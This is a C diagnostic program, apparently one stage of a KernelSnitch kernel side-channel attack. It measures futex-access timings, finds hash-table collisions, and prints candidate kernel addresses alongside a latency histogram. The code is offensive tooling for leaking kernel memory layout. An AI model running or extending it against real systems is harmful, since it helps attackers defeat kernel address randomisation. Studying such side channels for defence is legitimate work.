/* stage2_diag.c — 诊断 KernelSnitch 计时分布（只读） */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffd000000000ULL
#include "ks/kernelsnitch.h"

int main(void) {
  setvbuf(stdout, NULL, _IONBF, 0);
  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks =
      kernelsnitch_setup(960, 3, ncpu, 4, 1, 0);
  printf("[*] target measure before pile: %zu\n",
         __measure((size_t)&ks->inc_futex[128]));
  kernelsnitch_find_collisions(ks);
  printf("[*] target measure after pile:  %zu\n",
         __measure((size_t)&ks->inc_futex[128]));
  if (ks->futex_addrs[0]) {
    printf("[*] addr0 measure: %zu\n", __measure(ks->futex_addrs[0]));
  }
  /* histogram of 512 fresh candidate pages (same offset 0xc8) */
  size_t off = ((size_t)&ks->inc_futex[128]) & 0xfff;
  int buckets[8] = {0};
  size_t maxv = 0;
  for (int i = 0; i < 512; i++) {
    size_t id = ((size_t)(50000 + i) * 4096) | off;
    if (id >= FUTEX_SZ) break;
    size_t t = __measure((size_t)&ks->futexes[id]);
    if (t > maxv) maxv = t;
    int b = t < 25 ? 0 : t < 50 ? 1 : t < 100 ? 2 : t < 200 ? 3 : t < 400 ? 4 : t < 800 ? 5 : t < 1600 ? 6 : 7;
    buckets[b]++;
  }
  printf("[*] 512 fresh measurements: <25=%d <50=%d <100=%d <200=%d <400=%d <800=%d <1600=%d >=1600=%d max=%zu\n",
         buckets[0], buckets[1], buckets[2], buckets[3], buckets[4], buckets[5],
         buckets[6], buckets[7], maxv);
  /* measure stored collision candidates many times */
  for (size_t i = 0; i < ks->collisions; i++) {
    if (!ks->futex_addrs[i]) break;
    printf("[*] found[%zu]=%016zx measure=%zu\n", i, (size_t)ks->futex_addrs[i],
           __measure(ks->futex_addrs[i]));
  }
  return 0;
}
